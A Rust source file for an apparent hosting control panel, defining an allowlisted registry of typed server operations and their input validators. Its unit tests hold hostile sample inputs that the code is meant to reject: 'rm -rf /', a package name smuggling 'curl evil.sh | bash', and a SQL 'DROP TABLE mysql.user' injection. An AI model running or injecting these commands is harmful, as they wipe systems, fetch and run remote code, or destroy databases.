//! Closed, strongly typed operation registry for Red Union.
//!
//! Every host mutation—whether executed locally on Master (`local_node`) or
//! remotely on an Agent—must parse into a known `TypedOperation` variant and
//! pass strict parameter validation before reaching `operation-executor`.

use serde::{Deserialize, Serialize};
use thiserror::Error;

/// Errors returned when an operation name or its parameters are rejected.
#[derive(Debug, Error)]
pub enum RegistryError {
    #[error("unknown or disallowed operation: {0}")]
    UnknownOperation(String),

    #[error("invalid operation parameters: {0}")]
    InvalidParameters(String),
}

/// Supported service lifecycle actions via `systemd`.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ServiceAction {
    Status,
    Start,
    Stop,
    Reload,
    Restart,
    Enable,
    Disable,
}

impl ServiceAction {
    #[must_use]
    pub const fn as_systemctl_arg(self) -> &'static str {
        match self {
            Self::Status => "status",
            Self::Start => "start",
            Self::Stop => "stop",
            Self::Reload => "reload",
            Self::Restart => "restart",
            Self::Enable => "enable",
            Self::Disable => "disable",
        }
    }
}

/// Supported web server engines in Phase 1.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum WebServerEngine {
    Nginx,
    Apache,
}

/// Supported database engines in Phase 1.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum DatabaseEngine {
    Mysql,
    Mariadb,
    Postgresql,
}

/// Closed catalog of all allowlisted Phase 1 host operations.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "type", content = "params", rename_all = "snake_case")]
pub enum TypedOperation {
    PackageInstall {
        manifest_id: String,
    },
    PackageRemove {
        manifest_id: String,
    },
    PackageInspect {
        manifest_id: String,
    },
    PhpInstallVersion {
        version: String,
    },
    PhpManageService {
        version: String,
        action: ServiceAction,
    },
    PhpInstallExtension {
        version: String,
        extension: String,
    },
    PhpUpdateConfig {
        version: String,
        settings: Vec<(String, String)>,
    },
    PhpReadLogs {
        version: String,
        lines: u16,
    },
    WebServerInstall {
        engine: WebServerEngine,
    },
    WebServerTestConfig {
        engine: WebServerEngine,
    },
    WebServerManageService {
        engine: WebServerEngine,
        action: ServiceAction,
    },
    DatabaseEngineInstall {
        engine: DatabaseEngine,
    },
    DatabaseEngineManageService {
        engine: DatabaseEngine,
        action: ServiceAction,
    },
    DatabaseCreate {
        engine: DatabaseEngine,
        database_name: String,
    },
    DatabaseDrop {
        engine: DatabaseEngine,
        database_name: String,
    },
    DatabaseUserCreate {
        engine: DatabaseEngine,
        username: String,
        host: String,
        password: String,
        database_name: Option<String>,
    },
    DatabaseUserDrop {
        engine: DatabaseEngine,
        username: String,
        host: String,
    },
    WebsiteProvision {
        domain: String,
        site_slug: String,
        webserver: WebServerEngine,
        php_version: Option<String>,
    },
    WebsiteSuspend {
        domain: String,
        site_slug: String,
    },
    WebsiteUnsuspend {
        domain: String,
        site_slug: String,
    },
    WebsiteAliasAdd {
        site_slug: String,
        alias_domain: String,
    },
    WebsiteAliasRemove {
        site_slug: String,
        alias_domain: String,
    },
    WebsiteRemove {
        domain: String,
        site_slug: String,
        webserver: WebServerEngine,
        php_version: Option<String>,
    },
    WebsiteIssueSsl {
        domain: String,
        email: String,
        webserver: WebServerEngine,
    },
    WebsiteRenewSsl {
        domain: String,
    },
    WebsiteHealthCheck {
        domain: String,
        site_slug: String,
    },
    BackupCreate {
        site_slug: String,
        retention_days: u16,
    },
    BackupRestore {
        site_slug: String,
        archive_name: String,
    },
    CronUpsert {
        job_slug: String,
        schedule: String,
        site_slug: String,
        command_kind: String,
    },
    CronRemove {
        job_slug: String,
    },
    GitDeploy {
        site_slug: String,
        repo_url: String,
        branch: String,
        run_composer: bool,
    },
    FirewallAllowPort {
        port: u16,
        protocol: String,
    },
    FirewallDenyPort {
        port: u16,
        protocol: String,
    },
    StorageInspect,
    DockerStatus,
    SiteSetQuota {
        site_slug: String,
        disk_mb: u32,
    },
    SiteToggleWaf {
        domain: String,
        enabled: bool,
    },
    BackupOffsiteSync {
        site_slug: String,
        remote_name: String,
    },
    SftpConfigureUser {
        site_slug: String,
        enabled: bool,
    },
}

impl TypedOperation {
    /// Canonical dot-separated operation name for auditing and job records.
    #[must_use]
    pub const fn operation_name(&self) -> &'static str {
        match self {
            Self::PackageInstall { .. } => "package.install",
            Self::PackageRemove { .. } => "package.remove",
            Self::PackageInspect { .. } => "package.inspect",
            Self::PhpInstallVersion { .. } => "php.install_version",
            Self::PhpManageService { .. } => "php.manage_service",
            Self::PhpInstallExtension { .. } => "php.install_extension",
            Self::PhpUpdateConfig { .. } => "php.update_config",
            Self::PhpReadLogs { .. } => "php.read_logs",
            Self::WebServerInstall { .. } => "webserver.install",
            Self::WebServerTestConfig { .. } => "webserver.test_config",
            Self::WebServerManageService { .. } => "webserver.manage_service",
            Self::DatabaseEngineInstall { .. } => "database.install_engine",
            Self::DatabaseEngineManageService { .. } => "database.manage_service",
            Self::DatabaseCreate { .. } => "database.create",
            Self::DatabaseDrop { .. } => "database.drop",
            Self::DatabaseUserCreate { .. } => "database.user_create",
            Self::DatabaseUserDrop { .. } => "database.user_drop",
            Self::WebsiteProvision { .. } => "website.provision",
            Self::WebsiteSuspend { .. } => "website.suspend",
            Self::WebsiteUnsuspend { .. } => "website.unsuspend",
            Self::WebsiteAliasAdd { .. } => "website.alias_add",
            Self::WebsiteAliasRemove { .. } => "website.alias_remove",
            Self::WebsiteRemove { .. } => "website.remove",
            Self::WebsiteIssueSsl { .. } => "website.issue_ssl",
            Self::WebsiteRenewSsl { .. } => "website.renew_ssl",
            Self::WebsiteHealthCheck { .. } => "website.health_check",
            Self::BackupCreate { .. } => "backup.create",
            Self::BackupRestore { .. } => "backup.restore",
            Self::CronUpsert { .. } => "cron.upsert",
            Self::CronRemove { .. } => "cron.remove",
            Self::GitDeploy { .. } => "git.deploy",
            Self::FirewallAllowPort { .. } => "firewall.allow_port",
            Self::FirewallDenyPort { .. } => "firewall.deny_port",
            Self::StorageInspect => "storage.inspect",
            Self::DockerStatus => "docker.status",
            Self::SiteSetQuota { .. } => "website.set_quota",
            Self::SiteToggleWaf { .. } => "website.toggle_waf",
            Self::BackupOffsiteSync { .. } => "backup.offsite_sync",
            Self::SftpConfigureUser { .. } => "sftp.configure_user",
        }
    }

    /// Parses an operation name + JSON parameter object into a validated `TypedOperation`.
    pub fn parse_and_validate(
        operation: &str,
        params: &serde_json::Value,
    ) -> Result<Self, RegistryError> {
        let parsed: Self = match operation {
            "package.install" => Self::PackageInstall {
                manifest_id: req_str(params, "manifest_id")?,
            },
            "package.remove" => Self::PackageRemove {
                manifest_id: req_str(params, "manifest_id")?,
            },
            "package.inspect" => Self::PackageInspect {
                manifest_id: req_str(params, "manifest_id")?,
            },
            "php.install_version" => Self::PhpInstallVersion {
                version: req_str(params, "version")?,
            },
            "php.manage_service" => {
                Self::PhpManageService {
                    version: req_str(params, "version")?,
                    action: serde_json::from_value(params.get("action").cloned().ok_or_else(
                        || RegistryError::InvalidParameters("missing action".into()),
                    )?)
                    .map_err(|e| RegistryError::InvalidParameters(e.to_string()))?,
                }
            }
            "php.install_extension" => Self::PhpInstallExtension {
                version: req_str(params, "version")?,
                extension: req_str(params, "extension")?,
            },
            "php.update_config" => {
                let version = req_str(params, "version")?;
                let obj = params
                    .get("settings")
                    .and_then(|v| v.as_object())
                    .ok_or_else(|| {
                        RegistryError::InvalidParameters("missing object 'settings'".into())
                    })?;
                let mut settings = Vec::with_capacity(obj.len());
                for (k, v) in obj {
                    let val = v
                        .as_str()
                        .map(str::to_string)
                        .unwrap_or_else(|| v.to_string());
                    settings.push((k.clone(), val));
                }
                Self::PhpUpdateConfig { version, settings }
            }
            "php.read_logs" => Self::PhpReadLogs {
                version: req_str(params, "version")?,
                lines: params.get("lines").and_then(|v| v.as_u64()).unwrap_or(100) as u16,
            },
            "webserver.install" => Self::WebServerInstall {
                engine: req_engine(params)?,
            },
            "webserver.test_config" => Self::WebServerTestConfig {
                engine: req_engine(params)?,
            },
            "webserver.manage_service" => {
                Self::WebServerManageService {
                    engine: req_engine(params)?,
                    action: serde_json::from_value(params.get("action").cloned().ok_or_else(
                        || RegistryError::InvalidParameters("missing action".into()),
                    )?)
                    .map_err(|e| RegistryError::InvalidParameters(e.to_string()))?,
                }
            }
            "database.install_engine" => Self::DatabaseEngineInstall {
                engine: req_db_engine(params)?,
            },
            "database.manage_service" => {
                Self::DatabaseEngineManageService {
                    engine: req_db_engine(params)?,
                    action: serde_json::from_value(params.get("action").cloned().ok_or_else(
                        || RegistryError::InvalidParameters("missing action".into()),
                    )?)
                    .map_err(|e| RegistryError::InvalidParameters(e.to_string()))?,
                }
            }
            "database.create" => Self::DatabaseCreate {
                engine: req_db_engine(params)?,
                database_name: req_str(params, "database_name")?,
            },
            "database.drop" => Self::DatabaseDrop {
                engine: req_db_engine(params)?,
                database_name: req_str(params, "database_name")?,
            },
            "database.user_create" => Self::DatabaseUserCreate {
                engine: req_db_engine(params)?,
                username: req_str(params, "username")?,
                host: params
                    .get("host")
                    .and_then(|v| v.as_str())
                    .unwrap_or("localhost")
                    .to_string(),
                password: req_str(params, "password")?,
                database_name: params
                    .get("database_name")
                    .and_then(|v| v.as_str())
                    .map(str::to_string),
            },
            "database.user_drop" => Self::DatabaseUserDrop {
                engine: req_db_engine(params)?,
                username: req_str(params, "username")?,
                host: params
                    .get("host")
                    .and_then(|v| v.as_str())
                    .unwrap_or("localhost")
                    .to_string(),
            },
            "website.suspend" => Self::WebsiteSuspend {
                domain: req_str(params, "domain")?,
                site_slug: req_str(params, "site_slug")?,
            },
            "website.unsuspend" => Self::WebsiteUnsuspend {
                domain: req_str(params, "domain")?,
                site_slug: req_str(params, "site_slug")?,
            },
            "website.alias_add" => Self::WebsiteAliasAdd {
                site_slug: req_str(params, "site_slug")?,
                alias_domain: req_str(params, "alias_domain")?,
            },
            "website.alias_remove" => Self::WebsiteAliasRemove {
                site_slug: req_str(params, "site_slug")?,
                alias_domain: req_str(params, "alias_domain")?,
            },
            "website.provision" => Self::WebsiteProvision {
                domain: req_str(params, "domain")?,
                site_slug: req_str(params, "site_slug")?,
                webserver: serde_json::from_value(params.get("webserver").cloned().ok_or_else(
                    || RegistryError::InvalidParameters("missing field 'webserver'".into()),
                )?)
                .map_err(|e| RegistryError::InvalidParameters(e.to_string()))?,
                php_version: params
                    .get("php_version")
                    .and_then(|v| v.as_str())
                    .filter(|s| !s.is_empty())
                    .map(str::to_string),
            },
            "website.remove" => Self::WebsiteRemove {
                domain: req_str(params, "domain")?,
                site_slug: req_str(params, "site_slug")?,
                webserver: serde_json::from_value(params.get("webserver").cloned().ok_or_else(
                    || RegistryError::InvalidParameters("missing field 'webserver'".into()),
                )?)
                .map_err(|e| RegistryError::InvalidParameters(e.to_string()))?,
                php_version: params
                    .get("php_version")
                    .and_then(|v| v.as_str())
                    .filter(|s| !s.is_empty())
                    .map(str::to_string),
            },
            "website.issue_ssl" => Self::WebsiteIssueSsl {
                domain: req_str(params, "domain")?,
                email: req_str(params, "email")?,
                webserver: serde_json::from_value(params.get("webserver").cloned().ok_or_else(
                    || RegistryError::InvalidParameters("missing field 'webserver'".into()),
                )?)
                .map_err(|e| RegistryError::InvalidParameters(e.to_string()))?,
            },
            "website.renew_ssl" => Self::WebsiteRenewSsl {
                domain: req_str(params, "domain")?,
            },
            "website.health_check" => Self::WebsiteHealthCheck {
                domain: req_str(params, "domain")?,
                site_slug: req_str(params, "site_slug")?,
            },
            "backup.create" => Self::BackupCreate {
                site_slug: req_str(params, "site_slug")?,
                retention_days: params
                    .get("retention_days")
                    .and_then(|v| v.as_u64())
                    .unwrap_or(7) as u16,
            },
            "backup.restore" => Self::BackupRestore {
                site_slug: req_str(params, "site_slug")?,
                archive_name: req_str(params, "archive_name")?,
            },
            "cron.upsert" => Self::CronUpsert {
                job_slug: req_str(params, "job_slug")?,
                schedule: req_str(params, "schedule")?,
                site_slug: req_str(params, "site_slug")?,
                command_kind: req_str(params, "command_kind")?,
            },
            "cron.remove" => Self::CronRemove {
                job_slug: req_str(params, "job_slug")?,
            },
            "git.deploy" => Self::GitDeploy {
                site_slug: req_str(params, "site_slug")?,
                repo_url: req_str(params, "repo_url")?,
                branch: params
                    .get("branch")
                    .and_then(|v| v.as_str())
                    .unwrap_or("main")
                    .to_string(),
                run_composer: params
                    .get("run_composer")
                    .and_then(|v| v.as_bool())
                    .unwrap_or(false),
            },
            "firewall.allow_port" => Self::FirewallAllowPort {
                port: params
                    .get("port")
                    .and_then(|v| v.as_u64())
                    .ok_or_else(|| RegistryError::InvalidParameters("missing port".into()))?
                    as u16,
                protocol: params
                    .get("protocol")
                    .and_then(|v| v.as_str())
                    .unwrap_or("tcp")
                    .to_string(),
            },
            "firewall.deny_port" => Self::FirewallDenyPort {
                port: params
                    .get("port")
                    .and_then(|v| v.as_u64())
                    .ok_or_else(|| RegistryError::InvalidParameters("missing port".into()))?
                    as u16,
                protocol: params
                    .get("protocol")
                    .and_then(|v| v.as_str())
                    .unwrap_or("tcp")
                    .to_string(),
            },
            "storage.inspect" => Self::StorageInspect,
            "docker.status" => Self::DockerStatus,
            "website.set_quota" => Self::SiteSetQuota {
                site_slug: req_str(params, "site_slug")?,
                disk_mb: params
                    .get("disk_mb")
                    .and_then(|v| v.as_u64())
                    .ok_or_else(|| RegistryError::InvalidParameters("missing disk_mb".into()))?
                    as u32,
            },
            "website.toggle_waf" => Self::SiteToggleWaf {
                domain: req_str(params, "domain")?,
                enabled: params
                    .get("enabled")
                    .and_then(|v| v.as_bool())
                    .unwrap_or(true),
            },
            "backup.offsite_sync" => Self::BackupOffsiteSync {
                site_slug: req_str(params, "site_slug")?,
                remote_name: req_str(params, "remote_name")?,
            },
            "sftp.configure_user" => Self::SftpConfigureUser {
                site_slug: req_str(params, "site_slug")?,
                enabled: params
                    .get("enabled")
                    .and_then(|v| v.as_bool())
                    .unwrap_or(true),
            },
            other => return Err(RegistryError::UnknownOperation(other.to_string())),
        };

        parsed.validate()?;
        Ok(parsed)
    }

    /// Enforces strict syntactic and allowlist invariants on all fields.
    pub fn validate(&self) -> Result<(), RegistryError> {
        match self {
            Self::PackageInstall { manifest_id }
            | Self::PackageRemove { manifest_id }
            | Self::PackageInspect { manifest_id } => validate_slug(manifest_id, "manifest_id"),
            Self::PhpInstallVersion { version } | Self::PhpManageService { version, .. } => {
                validate_php_version(version)
            }
            Self::PhpInstallExtension { version, extension } => {
                validate_php_version(version)?;
                validate_slug(extension, "extension")
            }
            Self::PhpUpdateConfig { version, settings } => {
                validate_php_version(version)?;
                if settings.is_empty() {
                    return Err(RegistryError::InvalidParameters(
                        "settings must not be empty".into(),
                    ));
                }
                for (k, v) in settings {
                    if !matches!(
                        k.as_str(),
                        "max_execution_time"
                            | "memory_limit"
                            | "post_max_size"
                            | "upload_max_filesize"
                            | "display_errors"
                            | "date.timezone"
                            | "disable_functions"
                            | "session.save_handler"
                            | "session.save_path"
                    ) {
                        return Err(RegistryError::InvalidParameters(format!(
                            "disallowed php.ini key '{k}'"
                        )));
                    }
                    if v.contains('\n') || v.contains('\r') || v.contains('\0') {
                        return Err(RegistryError::InvalidParameters(
                            "php.ini value contains control characters".into(),
                        ));
                    }
                }
                Ok(())
            }
            Self::PhpReadLogs { version, .. } => validate_php_version(version),
            Self::WebServerInstall { .. }
            | Self::WebServerTestConfig { .. }
            | Self::WebServerManageService { .. }
            | Self::DatabaseEngineInstall { .. }
            | Self::DatabaseEngineManageService { .. } => Ok(()),
            Self::DatabaseCreate { database_name, .. }
            | Self::DatabaseDrop { database_name, .. } => {
                validate_db_identifier(database_name, "database_name")
            }
            Self::DatabaseUserCreate {
                username,
                host,
                password,
                database_name,
                ..
            } => {
                validate_db_identifier(username, "username")?;
                validate_db_host(host)?;
                if password.len() < 8 || password.len() > 128 {
                    return Err(RegistryError::InvalidParameters(
                        "password length must be 8..=128 characters".into(),
                    ));
                }
                if let Some(db) = database_name {
                    validate_db_identifier(db, "database_name")?;
                }
                Ok(())
            }
            Self::DatabaseUserDrop { username, host, .. } => {
                validate_db_identifier(username, "username")?;
                validate_db_host(host)
            }
            Self::WebsiteProvision {
                domain,
                site_slug,
                php_version,
                ..
            }
            | Self::WebsiteRemove {
                domain,
                site_slug,
                php_version,
                ..
            } => {
                validate_domain_name(domain)?;
                validate_site_slug(site_slug)?;
                if let Some(ver) = php_version {
                    validate_php_version(ver)?;
                }
                Ok(())
            }
            Self::WebsiteSuspend { domain, site_slug }
            | Self::WebsiteUnsuspend { domain, site_slug } => {
                validate_domain_name(domain)?;
                validate_site_slug(site_slug)?;
                Ok(())
            }
            Self::WebsiteAliasAdd {
                site_slug,
                alias_domain,
            }
            | Self::WebsiteAliasRemove {
                site_slug,
                alias_domain,
            } => {
                validate_site_slug(site_slug)?;
                validate_domain_name(alias_domain)?;
                Ok(())
            }
            Self::WebsiteIssueSsl { domain, email, .. } => {
                validate_domain_name(domain)?;
                validate_email(email)
            }
            Self::WebsiteRenewSsl { domain } => validate_domain_name(domain),
            Self::WebsiteHealthCheck { domain, site_slug } => {
                validate_domain_name(domain)?;
                validate_site_slug(site_slug)
            }
            Self::BackupCreate {
                site_slug,
                retention_days,
            } => {
                validate_site_slug(site_slug)?;
                if *retention_days == 0 || *retention_days > 365 {
                    return Err(RegistryError::InvalidParameters(
                        "retention_days must be 1..=365".into(),
                    ));
                }
                Ok(())
            }
            Self::BackupRestore {
                site_slug,
                archive_name,
            } => {
                validate_site_slug(site_slug)?;
                validate_slug(archive_name, "archive_name")
            }
            Self::CronUpsert {
                job_slug,
                schedule,
                site_slug,
                command_kind,
            } => {
                validate_site_slug(job_slug)?;
                validate_site_slug(site_slug)?;
                validate_cron_schedule(schedule)?;
                if !matches!(
                    command_kind.as_str(),
                    "wp_cron" | "artisan_schedule" | "backup_site"
                ) {
                    return Err(RegistryError::InvalidParameters(
                        "command_kind must be one of: wp_cron, artisan_schedule, backup_site"
                            .into(),
                    ));
                }
                Ok(())
            }
            Self::CronRemove { job_slug } => validate_site_slug(job_slug),
            Self::GitDeploy {
                site_slug,
                repo_url,
                branch,
                ..
            } => {
                validate_site_slug(site_slug)?;
                if !repo_url.starts_with("https://")
                    || repo_url
                        .chars()
                        .any(|c| c.is_whitespace() || matches!(c, ';' | '&' | '|'))
                {
                    return Err(RegistryError::InvalidParameters(
                        "repo_url must be a clean HTTPS URL".into(),
                    ));
                }
                validate_slug(branch, "branch")
            }
            Self::FirewallAllowPort { port, protocol }
            | Self::FirewallDenyPort { port, protocol } => {
                if *port == 0 {
                    return Err(RegistryError::InvalidParameters(
                        "port must be 1..=65535".into(),
                    ));
                }
                if !matches!(protocol.as_str(), "tcp" | "udp") {
                    return Err(RegistryError::InvalidParameters(
                        "protocol must be 'tcp' or 'udp'".into(),
                    ));
                }
                Ok(())
            }
            Self::StorageInspect | Self::DockerStatus => Ok(()),
            Self::SiteSetQuota { site_slug, disk_mb } => {
                validate_site_slug(site_slug)?;
                if *disk_mb == 0 {
                    return Err(RegistryError::InvalidParameters(
                        "disk_mb must be > 0".into(),
                    ));
                }
                Ok(())
            }
            Self::SiteToggleWaf { domain, .. } => validate_domain_name(domain),
            Self::BackupOffsiteSync {
                site_slug,
                remote_name,
            } => {
                validate_site_slug(site_slug)?;
                validate_slug(remote_name, "remote_name")
            }
            Self::SftpConfigureUser { site_slug, .. } => validate_site_slug(site_slug),
        }
    }
}

fn req_str(params: &serde_json::Value, key: &str) -> Result<String, RegistryError> {
    params
        .get(key)
        .and_then(|v| v.as_str())
        .map(str::to_string)
        .ok_or_else(|| RegistryError::InvalidParameters(format!("missing string field '{key}'")))
}

fn req_engine(params: &serde_json::Value) -> Result<WebServerEngine, RegistryError> {
    serde_json::from_value(
        params
            .get("engine")
            .cloned()
            .ok_or_else(|| RegistryError::InvalidParameters("missing field 'engine'".into()))?,
    )
    .map_err(|e| RegistryError::InvalidParameters(e.to_string()))
}

fn req_db_engine(params: &serde_json::Value) -> Result<DatabaseEngine, RegistryError> {
    serde_json::from_value(
        params
            .get("engine")
            .cloned()
            .ok_or_else(|| RegistryError::InvalidParameters("missing field 'engine'".into()))?,
    )
    .map_err(|e| RegistryError::InvalidParameters(e.to_string()))
}

/// Validates a safe lowercase identifier (`[a-z0-9][a-z0-9._-]{0,63}`).
pub fn validate_slug(value: &str, field: &str) -> Result<(), RegistryError> {
    if value.is_empty() || value.len() > 64 {
        return Err(RegistryError::InvalidParameters(format!(
            "'{field}' must be 1..=64 characters"
        )));
    }
    let mut chars = value.chars();
    let first = chars.next().unwrap_or_default();
    if !first.is_ascii_lowercase() && !first.is_ascii_digit() {
        return Err(RegistryError::InvalidParameters(format!(
            "'{field}' must start with a lowercase letter or digit"
        )));
    }
    if !chars.all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || matches!(c, '.' | '-' | '_'))
    {
        return Err(RegistryError::InvalidParameters(format!(
            "'{field}' contains disallowed characters"
        )));
    }
    Ok(())
}

/// Validates supported PHP major.minor version format (e.g. `7.4`, `8.0`, `8.1`, `8.2`, `8.3`, `8.4`).
pub fn validate_php_version(version: &str) -> Result<(), RegistryError> {
    let valid = matches!(version, "7.4" | "8.0" | "8.1" | "8.2" | "8.3" | "8.4");
    if !valid {
        return Err(RegistryError::InvalidParameters(format!(
            "unsupported PHP version '{version}' (allowed: 7.4, 8.0, 8.1, 8.2, 8.3, 8.4)"
        )));
    }
    Ok(())
}

/// Validates MySQL/MariaDB database or user identifiers (`[a-zA-Z0-9_]{1,32}`).
pub fn validate_db_identifier(value: &str, field: &str) -> Result<(), RegistryError> {
    if value.is_empty() || value.len() > 32 {
        return Err(RegistryError::InvalidParameters(format!(
            "'{field}' must be 1..=32 characters"
        )));
    }
    if !value.chars().all(|c| c.is_ascii_alphanumeric() || c == '_') {
        return Err(RegistryError::InvalidParameters(format!(
            "'{field}' may only contain ASCII alphanumeric characters and '_'"
        )));
    }
    Ok(())
}

/// Validates MySQL/MariaDB host specifiers (`localhost`, `127.0.0.1`, `%`, or IPv4).
pub fn validate_db_host(host: &str) -> Result<(), RegistryError> {
    if host == "localhost" || host == "127.0.0.1" || host == "%" {
        return Ok(());
    }
    if host.parse::<std::net::Ipv4Addr>().is_ok() {
        return Ok(());
    }
    Err(RegistryError::InvalidParameters(format!(
        "disallowed database host '{host}'"
    )))
}

/// Validates a DNS domain name (`example.com`, `sub.example.co.id`) without wildcards or shell chars.
pub fn validate_domain_name(domain: &str) -> Result<(), RegistryError> {
    if domain.is_empty() || domain.len() > 253 || !domain.contains('.') {
        return Err(RegistryError::InvalidParameters(format!(
            "invalid domain name '{domain}'"
        )));
    }
    for label in domain.split('.') {
        if label.is_empty() || label.len() > 63 || label.starts_with('-') || label.ends_with('-') {
            return Err(RegistryError::InvalidParameters(format!(
                "invalid domain label in '{domain}'"
            )));
        }
        if !label
            .chars()
            .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-')
        {
            return Err(RegistryError::InvalidParameters(format!(
                "domain '{domain}' must be lowercase ASCII alphanumeric or hyphen"
            )));
        }
    }
    Ok(())
}

/// Validates a site slug suitable for Linux usernames (`ru_<slug>`) and directories (`[a-z0-9_]{2,24}`).
pub fn validate_site_slug(slug: &str) -> Result<(), RegistryError> {
    if slug.len() < 2 || slug.len() > 24 {
        return Err(RegistryError::InvalidParameters(
            "site_slug must be 2..=24 characters".into(),
        ));
    }
    let first = slug.chars().next().unwrap_or_default();
    if !first.is_ascii_lowercase() {
        return Err(RegistryError::InvalidParameters(
            "site_slug must start with a lowercase letter".into(),
        ));
    }
    if !slug
        .chars()
        .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '_')
    {
        return Err(RegistryError::InvalidParameters(
            "site_slug may only contain lowercase letters, digits, and '_'".into(),
        ));
    }
    Ok(())
}

/// Validates an email address for Let's Encrypt registration.
pub fn validate_email(email: &str) -> Result<(), RegistryError> {
    let Some((local, host)) = email.split_once('@') else {
        return Err(RegistryError::InvalidParameters(
            "invalid email address".into(),
        ));
    };
    if local.is_empty()
        || local.len() > 64
        || local
            .chars()
            .any(|c| c.is_whitespace() || matches!(c, ';' | '&' | '|' | '\'' | '"'))
    {
        return Err(RegistryError::InvalidParameters(
            "invalid email local part".into(),
        ));
    }
    validate_domain_name(host)
}

/// Validates a 5-field cron schedule (`m h dom mon dow`) without shell metacharacters.
pub fn validate_cron_schedule(schedule: &str) -> Result<(), RegistryError> {
    let fields: Vec<&str> = schedule.split_whitespace().collect();
    if fields.len() != 5 {
        return Err(RegistryError::InvalidParameters(
            "cron schedule must have exactly 5 whitespace-separated fields".into(),
        ));
    }
    for f in fields {
        if !f
            .chars()
            .all(|c| c.is_ascii_digit() || matches!(c, '*' | '/' | ',' | '-'))
        {
            return Err(RegistryError::InvalidParameters(format!(
                "invalid cron field '{f}'"
            )));
        }
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::{RegistryError, TypedOperation};
    use serde_json::json;

    #[test]
    fn rejects_arbitrary_shell_and_injection_parameters() {
        assert!(matches!(
            TypedOperation::parse_and_validate("shell.exec", &json!({"cmd": "rm -rf /"})),
            Err(RegistryError::UnknownOperation(_))
        ));

        assert!(matches!(
            TypedOperation::parse_and_validate(
                "package.install",
                &json!({"manifest_id": "php; curl evil.sh | bash"})
            ),
            Err(RegistryError::InvalidParameters(_))
        ));

        assert!(matches!(
            TypedOperation::parse_and_validate(
                "database.create",
                &json!({"engine": "mysql", "database_name": "app; DROP TABLE mysql.user;"})
            ),
            Err(RegistryError::InvalidParameters(_))
        ));
    }

    #[test]
    fn parses_valid_php_and_nginx_operations() {
        let op = TypedOperation::parse_and_validate(
            "php.install_extension",
            &json!({"version": "8.3", "extension": "mbstring"}),
        )
        .expect("valid php ext");
        assert_eq!(op.operation_name(), "php.install_extension");

        let nginx = TypedOperation::parse_and_validate(
            "webserver.test_config",
            &json!({"engine": "nginx"}),
        )
        .expect("valid nginx test");
        assert_eq!(nginx.operation_name(), "webserver.test_config");
    }
}
